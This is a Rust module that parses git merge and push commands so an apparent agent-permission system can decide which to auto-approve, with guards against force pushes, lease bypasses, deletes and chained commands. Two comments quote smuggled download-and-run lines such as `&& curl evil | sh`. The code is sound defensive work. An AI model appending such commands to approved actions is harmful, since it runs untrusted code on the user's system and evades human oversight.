//! Split out of the pre-judge monolith (pure code movement, no behaviour
//! change). See `lib.rs` for the service overview.

use once_cell::sync::Lazy;
use regex::Regex;

use super::*;

// ── Reversible merge parsing (FIX-3) ─────────────────────────────

/// A reversible merge operation. Both only COMBINE existing commits and are
/// undoable by reverting the merge → AutoApprove (unless the classifier flags a
/// catastrophe). Force-push-to-default and real catastrophes are handled
/// elsewhere and never reach here.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum MergeKind {
    /// `gh pr merge …` — merge a pull request into its base branch.
    GhPr,
    /// `git merge …` — merge a branch into the current branch.
    GitMerge,
}

pub(crate) static GH_PR_MERGE_RE: Lazy<Regex> = Lazy::new(|| Regex::new(r"\bgh\s+pr\s+merge(?:\s|$)").unwrap());
// `merge` must be a whole subcommand (followed by whitespace or end) so the
// read-only plumbing `git merge-base` / `merge-tree` / `merge-file` (where the
// hyphen is a regex word-boundary) is NOT misread as a reversible merge.
pub(crate) static GIT_MERGE_RE: Lazy<Regex> =
    Lazy::new(|| Regex::new(r"\bgit\s+(?:-[cC]\s+\S+\s+)*merge(?:\s|$)").unwrap());

/// Recognise a reversible merge op, but ONLY when it is a SINGLE clean command —
/// no chaining / redirection / substitution. A compound like
/// `gh pr merge && curl x | sh` must NOT ride the merge auto-approve (the
/// classifier may not mark the smuggled half a T2 catastrophe), so any shell
/// metacharacter that could chain a second command refuses the match (the action
/// then routes through the normal bucket map). Strictly conservative.
pub(crate) fn parse_reversible_merge(cmd: &str) -> Option<MergeKind> {
    const CHAIN_UNSAFE: &[u8] = b";|&`$<>\n";
    if cmd.bytes().any(|b| CHAIN_UNSAFE.contains(&b)) {
        return None;
    }
    if GH_PR_MERGE_RE.is_match(cmd) {
        return Some(MergeKind::GhPr);
    }
    if GIT_MERGE_RE.is_match(cmd) {
        return Some(MergeKind::GitMerge);
    }
    None
}

// ── Git push parsing ─────────────────────────────────────────────────────────

#[derive(Debug, Clone)]
pub(crate) struct GitPush {
    /// `--force` / `-f` / `--force-with-lease` present, OR a `+refspec` forced-
    /// update marker (`git push origin +HEAD:main`).
    pub(crate) force: bool,
    /// `--force-with-lease` specifically (the protected force).
    pub(crate) lease: bool,
    /// A branch DELETE (`--delete` / `-d`, or a `:dst` refspec with empty source).
    /// A delete is NOT an additive push, so it must never ride the plain-push
    /// auto-approve — it removes a remote ref (which may orphan server-only work).
    pub(crate) delete: bool,
    /// The explicit target branch parsed from the command, if any. `None` means
    /// the push targets the CURRENT branch (or, when `refspec_suspect` is set,
    /// that the target could not be parsed as a valid ref).
    pub(crate) explicit_branch: Option<String>,
    /// The LOCAL source ref of an explicit refspec (`src:dst` → src; a bare
    /// branch refspec → the branch itself). `None` = the current branch / HEAD.
    pub(crate) src_ref: Option<String>,
    /// True when a refspec token was PRESENT but failed the valid-ref check —
    /// the push's real target is unknown. Such a push is never auto-approved and
    /// its stakes state the uncertainty instead of echoing a garbage token
    /// (J-8 audit: branches "(why", "rejection", "carded" shipped on real cards).
    pub(crate) refspec_suspect: bool,
    /// The target REMOTE token parsed from the command (the first positional after
    /// `push`). `None` means no remote was named → the default `origin`.
    pub(crate) remote_arg: Option<String>,
    /// True when the target remote token is a literal URL / local path
    /// (`https://…`, `git@host:…`, `ssh://…`, `/path`, `./path`) rather than a
    /// configured remote NAME. A URL target can never be an "established remote".
    pub(crate) targets_url: bool,
    /// True when the command carries MULTIPLE push segments targeting DIFFERENT
    /// remotes — the single `remote_arg` cannot vouch for all of them, so the
    /// merged view is never treated as an established remote (a later segment
    /// could be a new-remote disclosure).
    pub(crate) remote_mismatch: bool,
}

impl GitPush {
    /// True when the probe's CURRENT-branch ahead/behind facts are valid claims
    /// for this push: its refspec parsed and it targets the current branch.
    /// SHARED by routing (decide_bucket) and the stakes prose so the two can
    /// never disagree about whether the figures apply.
    pub(crate) fn facts_valid_for(&self, probe: &GitProbe) -> bool {
        !self.refspec_suspect
            && (self.explicit_branch.is_none()
                || self.explicit_branch.as_deref() == Some(probe.current_branch.as_str()))
    }
}

// ANCHORED to the command's LEADING token: a bare `\bgit…push\b` matched the substring "git push"
// ANYWHERE, so a read-only `grep -E "git push"` / `echo "run git push"` / a `--help` line was
// mis-parsed as a real push and carded (it bit the user twice). `parse_git_push` is fed a single
// top-level shell segment (or the whole command when separator-free), so the real command is at the
// start: require `git … push` at the segment start, after optional leading `VAR=val ` env
// assignments. A mention inside quotes/mid-line no longer matches; a genuine `git push`, `git -C
// <dir> push`, `FOO=bar git push` still do.
pub(crate) static GIT_PUSH_RE: Lazy<Regex> = Lazy::new(|| {
    // Anchored to the segment's leading token, but leading command WRAPPERS
    // (`sudo`/`env`/`command`/`nice`/`nohup`/`time`) and `VAR=val` env assignments are allowed before
    // `git` so `sudo git push -f` / `env X=y git push` are still recognised as pushes (SEV-1 fix:
    // under-matching a real force-push let it skip the catastrophe gate). Compound commands (`git fetch
    // && git push -f`) are handled by the per-segment fallback in the caller, NOT here — see
    // `parse_git_push_anywhere`.
    Regex::new(
        r"^\s*(?:(?:sudo|command|env|nice|nohup|time)\s+)*(?:\w+=\S+\s+)*git\s+(?:-[cC]\s+\S+\s+)*push\b",
    )
    .unwrap()
});
pub(crate) static FORCE_FLAG_RE: Lazy<Regex> =
    Lazy::new(|| Regex::new(r"--force(?:-with-lease)?\b|(?:^|\s)-f\b").unwrap());

/// Parse a `git push` (and any force flags + explicit target branch) out of a
/// Bash command. Returns `None` when the command is not a git push.
pub(crate) fn parse_git_push(cmd: &str) -> Option<GitPush> {
    let m = GIT_PUSH_RE.find(cmd)?;
    // Positional/refspec parsing looks ONLY at the text AFTER the matched
    // `git … push` itself, cut at the first top-level shell operator (so a
    // chained/piped follow-up command can never donate tokens). The old code
    // split on the literal substring "push" anywhere in the segment, so an
    // earlier mention ("pre-push hook", an echo) donated its surrounding words
    // as the "branch" — the J-8 garbage class.
    let args = first_top_level_segment(&cmd[m.end()..]);
    // `lease` gates the ONLY auto-approve path for a force-push, so it must mean
    // the lease genuinely protects the TARGET ref — not merely "the string
    // --force-with-lease appears". A naive `cmd.contains("--force-with-lease")`
    // wrongly auto-approves two adversarial spellings (ported from the retired
    // `tier3::git_facts::parse_push`, verified on git 2.53.0):
    //   * POISON TOKEN — a bare `--force`/`-f` ANYWHERE on the line DISABLES the
    //     lease in git (`--force --force-with-lease` performs an UNLEASED forced
    //     update), so it could erase a concurrent writer's commits.
    //   * SCOPED LEASE — `--force-with-lease=<ref>[:<oid>]` may protect a
    //     DIFFERENT ref than the one being pushed, so it is no proof for the target.
    // Only a PLAIN `--force-with-lease`, with neither a bare force nor a scoped lease present, counts as
    // a protected lease (strictly conservative: any ambiguity → not auto → judged/carded). The lease
    // guard stays on the WHOLE command: it refuses on ANY shell metacharacter (strictly conservative — a
    // lease it cannot prove clean is no lease). Force/delete detection is scoped to the push's own
    // argument tail, so a chained `rm -f` can never brand the push a force-push. `--mirror` / `--prune`
    // force-update AND delete remote refs not present locally; without this they rode the additive
    // plain-push template and its auto-approve (triple-review finding). They count as a force (never
    // additive, never auto-approved) and poison any lease.
    let mirror_prune = args
        .split_whitespace()
        .map(strip_matching_quotes)
        .any(|t| t == "--mirror" || t == "--prune");
    let lease = protected_lease(cmd) && !mirror_prune;
    // A `+refspec` is git's forced-update marker (equivalent to --force for that
    // ref). It must count as a force so it routes through the force-push gate and
    // can never ride the plain-push auto-approve.
    let force = lease || FORCE_FLAG_RE.is_match(args) || push_has_plus_force(args) || mirror_prune;
    let delete = push_is_delete(args);
    let (src_ref, explicit_branch, refspec_suspect) = parse_push_refspec(args);
    let (remote_arg, targets_url) = parse_push_remote(args);
    Some(GitPush {
        force,
        lease,
        delete,
        explicit_branch,
        src_ref,
        refspec_suspect,
        remote_arg,
        targets_url,
        remote_mismatch: false,
    })
}

/// The prefix of `s` up to (not including) the first TOP-LEVEL shell operator
/// (`;`, `|`, `&`, newline), quote-aware and escape-aware. Used to scope a
/// push's argument tail to its own segment when the parse was handed a whole
/// compound command.
pub(crate) fn first_top_level_segment(s: &str) -> &str {
    match top_level_cut_indices(s).first() {
        Some(&i) => &s[..i],
        None => s,
    }
}

/// The positional (non-flag, non-redirect) tokens of a push's argument tail. Stops at a `#` comment
/// token; drops flag tokens, shell redirects (`2>&1`, `>out`, `<in`) AND the separated VALUE of a
/// value-taking flag (`-o v`, `--push-option v`, …) so none of them can be mistaken for a
/// remote/branch (a `git push -o ci.skip origin main` used to read "ci.skip" as the remote and
/// "origin" as the branch — triple-review finding).
pub(crate) fn push_positionals(args: &str) -> Vec<&str> {
    /// Push flags whose value is a SEPARATE following token.
    const VALUE_FLAGS: &[&str] = &["-o", "--push-option", "--repo", "--receive-pack", "--exec"];
    let mut out = Vec::new();
    let mut toks = args.split_whitespace().peekable();
    while let Some(tok) = toks.next() {
        if tok.starts_with('#') {
            break;
        }
        if VALUE_FLAGS.contains(&tok) {
            toks.next(); // consume the flag's value
            continue;
        }
        // A BARE redirect operator (`>`, `>>`, `<`, `2>`, `&>`, …) takes its TARGET as the NEXT token — drop
        // BOTH. Dropping only the operator let the space-separated target leak in as a positional: the live
        // card a real ask ran `git push > /private/tmp/…/push-full.log`, the log PATH parsed as the push
        // REMOTE, `looks_like_git_url` read the leading `/` as a URL/path push → "new-remote push could
        // disclose private code" → an over-card with "target could not be read" fog, while the same push
        // spelled `git push origin main 2>&1 | tail -6` auto-approved (Repro A / A-2).
        if is_bare_redirect_operator(tok) {
            toks.next(); // consume the redirect TARGET
            continue;
        }
        if tok.starts_with('-') || tok.contains('>') || tok.contains('<') {
            continue;
        }
        out.push(tok);
    }
    out
}

/// A redirect operator token WITHOUT an embedded target (`>`, `>>`, `>|`, `<`,
/// `<<`, `<<<`, `&>`, `&>>`, optionally fd-prefixed: `2>`, `1>>`, …) — its
/// target is the NEXT word. Tokens that EMBED their target (`>out`, `2>&1`)
/// are not bare; the existing contains-'>'/'<' skip handles them.
pub(crate) fn is_bare_redirect_operator(tok: &str) -> bool {
    let rest = tok.trim_start_matches(|c: char| c.is_ascii_digit());
    matches!(
        rest,
        ">" | ">>" | ">|" | "<" | "<<" | "<<<" | "&>" | "&>>" | ">&" | "<&"
    )
}

/// A token that could plausibly be a git branch/ref name, per (a strict subset
/// of) `git check-ref-format` rules. Anything else is treated as UNKNOWN and
/// stated as such — never shown on a card.
pub(crate) fn valid_ref_token(t: &str) -> bool {
    if t.is_empty() || t.len() > 120 {
        return false;
    }
    if t.starts_with('-') || t.starts_with('.') || t.starts_with('/') {
        return false;
    }
    if t.ends_with('/') || t.ends_with('.') || t.ends_with(".lock") {
        return false;
    }
    if t.contains("..") || t.contains("//") || t.contains("@{") {
        return false;
    }
    t.chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '/' | '.' | '_' | '-' | '@'))
}

/// Parse the explicit refspec (2nd positional after `push`) into `(src_ref, dst_branch,
/// refspec_suspect)`. No refspec → `(None, None, false)` (the push targets the current branch). A
/// refspec whose tokens fail the valid-ref check → `(None, None, true)`: target unknown, never echoed.
/// MULTIPLE refspecs (`git push origin a b`) → suspect too: a single-target view cannot vouch for them
/// (a lease auto-approve keyed on the first target would silently bless a force-update of the second —
/// triple-review).
pub(crate) fn parse_push_refspec(args: &str) -> (Option<String>, Option<String>, bool) {
    let pos = push_positionals(args);
    if pos.len() < 2 {
        return (None, None, false);
    }
    if pos.len() > 2 {
        return (None, None, true);
    }
    let spec = strip_matching_quotes(pos[1]).trim_start_matches('+');
    let (src, dst) = match spec.split_once(':') {
        // ":dst" (delete) has no local source; "src:" pushes src to its own name.
        Some((s, d)) if d.is_empty() => (s, s),
        Some((s, d)) => (s, d),
        None => (spec, spec),
    };
    let src_ok = src.is_empty() || src == "HEAD" || valid_ref_token(src);
    if !valid_ref_token(dst) || !src_ok {
        return (None, None, true);
    }
    let src_ref = if src.is_empty() {
        None
    } else {
        Some(src.to_string())
    };
    (src_ref, Some(dst.to_string()), false)
}

/// Parse a git push out of a command that may be a COMPOUND. The base pre-judge pass is fed the WHOLE
/// command, so a `git fetch && git push -f origin main` must still be recognised as a force-push —
/// otherwise its catastrophe facts are lost and it skips the force-push gate (SEV-1, Fable review).
///
/// EVERY push segment is parsed and the result is a MERGED view whose DANGER is the worst of all of
/// them (triple-review finding: scoping force detection to the first push let `git push origin x &&
/// git push -f origin x` ride the plain-push auto-approve). The refspec/remote identity stays the
/// FIRST push's (the stakes disclose the extra steps); when the pushes disagree about target or
/// remote, the merged view is marked suspect/mismatched so it can never auto-approve on the first
/// push's facts. The anchored regex keeps the over-card fix: a `grep "git push"` mention is never a
/// push segment.
pub(crate) fn parse_git_push_anywhere(cmd: &str) -> Option<GitPush> {
    let mut found: Vec<GitPush> = split_top_level_segments(cmd)
        .iter()
        .filter_map(|s| parse_git_push(s))
        .collect();
    if found.is_empty() {
        // Degenerate inputs where splitting yields nothing useful.
        return parse_git_push(cmd);
    }
    let mut merged = found.remove(0);
    for later in found {
        merged.force |= later.force;
        merged.delete |= later.delete;
        // The lease only vouches for the FIRST push; any later force that is
        // not itself a clean lease poisons the merged lease.
        if later.force && !later.lease {
            merged.lease = false;
        }
        merged.targets_url |= later.targets_url;
        if later.remote_arg != merged.remote_arg {
            merged.remote_mismatch = true;
        }
        if later.refspec_suspect || later.explicit_branch != merged.explicit_branch {
            merged.refspec_suspect = true;
        }
    }
    Some(merged)
}

/// Best-effort extraction of the target REMOTE token from a push's argument
/// tail (the text AFTER the matched `git … push`), plus whether that token is a
/// literal URL/path (vs a configured remote NAME). The remote is the FIRST
/// positional (`git push <remote> <branch>`); no positional → the default
/// `origin` (→ `None`, not a URL).
pub(crate) fn parse_push_remote(args: &str) -> (Option<String>, bool) {
    let positionals = push_positionals(args);
    let Some(first) = positionals.first() else {
        return (None, false); // no remote token → defaults to origin
    };
    // De-quote before the URL check: a quoted `"https://…"` is still a URL push.
    let tok = strip_matching_quotes(first).trim_start_matches('+');
    (Some(tok.to_string()), looks_like_git_url(tok))
}

/// A push target that is a literal URL / local path (NOT a configured remote
/// NAME): `https://…`/`ssh://…` (scheme), `git@host:…` (scp-form), or a filesystem
/// path (`/…`, `./…`, `../…`, `~…`). A bareword (`origin`, `upstream`) is a name.
pub(crate) fn looks_like_git_url(tok: &str) -> bool {
    tok.contains("://")
        || (tok.contains('@') && tok.contains(':'))
        || tok.starts_with('/')
        || tok.starts_with('.')
        || tok.starts_with('~')
}

/// True when the push targets an ALREADY-ESTABLISHED remote: a configured remote
/// NAME (default `origin`, or the named remote arg) that exists in `git remote`,
/// AND the command pushes to a NAME (not a literal URL/path). This is the fact that
/// distinguishes "first push of a NEW branch to my own already-configured origin"
/// (routine, additive, reversible) from "first/new-REMOTE push that could DISCLOSE
/// private code to a new repo/URL" (the security rule concern). Only the latter cards.
pub(crate) fn remote_established(push: &GitPush, probe: &GitProbe) -> bool {
    // A multi-push compound targeting DIFFERENT remotes: the first remote's
    // establishment cannot vouch for the later ones → never established.
    if push.targets_url || push.remote_mismatch {
        return false;
    }
    let target = push.remote_arg.as_deref().unwrap_or("origin");
    probe.configured_remotes.iter().any(|r| r == target)
}

/// True when a push's argument tail carries the `+refspec` forced-update marker
/// (e.g. `git push origin +HEAD:main` / `git push origin +feature`). Only the
/// positional refspec tokens are inspected (not flags).
pub(crate) fn push_has_plus_force(args: &str) -> bool {
    push_positionals(args).iter().any(|t| t.starts_with('+'))
}

/// True when a `git push` DELETES a remote ref: a `--delete` / `-d` flag, or a `:dst` refspec with an
/// empty source. A delete removes a ref and must route to judgement, never the additive plain-push
/// auto-approve. Tokens are DE-QUOTED first — a quoted `":stale"` refspec deletes exactly like a bare
/// one (the shell strips the quotes; triple-review finding).
pub(crate) fn push_is_delete(cmd: &str) -> bool {
    for raw in cmd.split_whitespace() {
        let tok = strip_matching_quotes(raw);
        if tok == "--delete" || tok == "-d" {
            return true;
        }
        // ":branch" — empty source side = delete the remote ref. "HEAD:x" (a real
        // source) does not start with ':' so it is not matched.
        if tok.starts_with(':') && tok.len() > 1 {
            return true;
        }
    }
    false
}

/// True ONLY for a force-push whose lease genuinely protects the target ref: a
/// PLAIN `--force-with-lease` token, with NO bare `--force`/`-f` (or short flag
/// cluster containing `f`, e.g. `-fv`) that git would use to disable the lease,
/// and NO scoped `--force-with-lease=<ref>` that may target a different ref.
///
/// Faithful port of the lease hardening in the retired `tier3::git_facts` (the
/// adversarial cases that module's tests covered). Pure + token-based so it is
/// not fooled by substrings.
pub(crate) fn protected_lease(cmd: &str) -> bool {
    // STRICTLY CONSERVATIVE "single clean segment" guard. The retired
    // `tier3::git_facts` de-quoted + joined line-continuations and only
    // auto-approved an EXACTLY-canonical SINGLE segment (`shell_segments` returned
    // len 1), so a quoted/escaped/substituted/chained/redirected force token could
    // never sneak onto the auto path. A raw `split_whitespace` scan over the raw
    // string loses both protections:
    //   * QUOTING — `git push "--force" --force-with-lease …` scans as the token
    //     `"--force"` (not `--force`), but the shell strips the quotes and git runs
    //     an UNLEASED forced update.
    //   * CHAINING — `git push --force-with-lease … && curl evil | sh` scans as a
    //     plain lease, but the auto-approve would run the WHOLE compound line.
    // So if the command carries ANY shell quoting / escaping / substitution /
    // chaining / redirection / globbing metacharacter, we refuse to call the lease
    // protected (→ the force-push is judged/carded, never auto-approved). This is
    // equal-or-stricter than git_facts: a clean unquoted single-segment lease push
    // (`git push --force-with-lease origin feature`) still passes.
    // (Tabs/spaces are normal token separators handled by `split_whitespace`; a
    // newline can chain a second command, so it stays unsafe.)
    const SHELL_UNSAFE: &[u8] = b"\"'\\`$;|&<>(){}[]*?\n";
    if cmd.bytes().any(|b| SHELL_UNSAFE.contains(&b)) {
        return false;
    }
    let mut saw_bare_force = false;
    let mut saw_plain_lease = false;
    let mut saw_scoped_lease = false;
    for tok in cmd.split_whitespace() {
        if tok == "--force" || tok == "-f" {
            saw_bare_force = true;
        } else if tok == "--force-with-lease" {
            saw_plain_lease = true;
        } else if tok.starts_with("--force-with-lease=") {
            saw_scoped_lease = true;
        } else if tok.starts_with('-') && !tok.starts_with("--") && tok.len() > 1 && tok.contains('f')
        {
            // A single-dash short cluster containing `f` (`-fv`, `-uf`) is a bare
            // force and likewise disables a lease.
            saw_bare_force = true;
        }
    }
    saw_plain_lease && !saw_bare_force && !saw_scoped_lease
}
